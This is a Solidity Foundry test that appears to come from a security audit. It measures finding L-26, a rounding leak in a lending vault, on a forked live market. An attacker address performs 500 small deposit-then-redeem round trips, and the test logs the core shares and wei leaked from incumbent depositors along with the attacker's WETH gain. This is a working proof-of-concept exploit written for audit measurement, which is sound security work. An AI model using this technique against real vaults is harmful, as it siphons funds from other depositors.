// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity 0.8.36;

import {LiveStack} from "./LiveStack.sol";
import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Position} from "@lido-lend/src/interfaces/IMorpho.sol";

/// @notice L-26 (acknowledged): deposit -> immediate redeem can burn more managed core supply shares
///         than the deposit created. Measure the leak per round trip IN WEI on the live market, and the
///         core share price that bounds it.
contract L26Leak is LiveStack {
    function setUp() public {
        _live();
        alice = makeAddr("alice");
        mallory = makeAddr("mallory");
        _giveWeth(alice, 1000e18);
        vm.prank(alice);
        IERC20(WETH).approve(VAULT, type(uint256).max);
        vm.prank(alice);
        vault.deposit(500e18, alice);
    }

    function _managed() internal view returns (uint256) {
        (bool ok, bytes memory d) = VAULT.staticcall(abi.encodeWithSignature("managedSupplyShares()"));
        require(ok);
        return abi.decode(d, (uint256));
    }

    function _coreShares() internal view returns (uint256) {
        return _pos(VAULT).supplyShares;
    }

    function test_L26_measureLeakPerRoundTrip() public {
        (uint256 sa, uint256 ss,,,) = _mkt();
        console2.log("core totalSupplyAssets", sa);
        console2.log("core totalSupplyShares", ss);
        // wei per core supply share, scaled 1e12 for readability
        console2.log("wei per core share x1e12     ", sa * 1e12 / ss);

        _giveWeth(mallory, 10e18);
        vm.prank(mallory);
        IERC20(WETH).approve(VAULT, type(uint256).max);

        uint256 m0 = _managed();
        uint256 c0 = _coreShares();
        uint256 g0 = IERC20(WETH).balanceOf(mallory);

        uint256 N = 500;
        uint256 leakingTrips;
        for (uint256 i; i < N; ++i) {
            uint256 cBefore = _coreShares();
            vm.prank(mallory);
            vault.deposit(2 + (i % 97), mallory); // sweep small amounts to cross rounding boundaries
            uint256 bal = vault.balanceOf(mallory);
            vm.prank(mallory);
            vault.redeem(bal, mallory, mallory);
            uint256 cAfter = _coreShares();
            if (cBefore > cAfter) ++leakingTrips;
        }
        console2.log("trips on which the vault's core shares FELL", leakingTrips);
        uint256 m1 = _managed();
        uint256 c1 = _coreShares();
        uint256 g1 = IERC20(WETH).balanceOf(mallory);

        console2.log("round trips", N);
        console2.log("core shares leaked over all trips  ", c0 > c1 ? c0 - c1 : 0);
        uint256 leakedShares = c0 > c1 ? c0 - c1 : 0;
        uint256 leakedWei = leakedShares * sa / ss;
        console2.log("value leaked from incumbents (loan wei, floor)", leakedWei);
        console2.log("attacker WETH delta (wei, signed via underflow guard)", g1 > g0 ? int256(g1 - g0) : -int256(g0 - g1));
    }
}
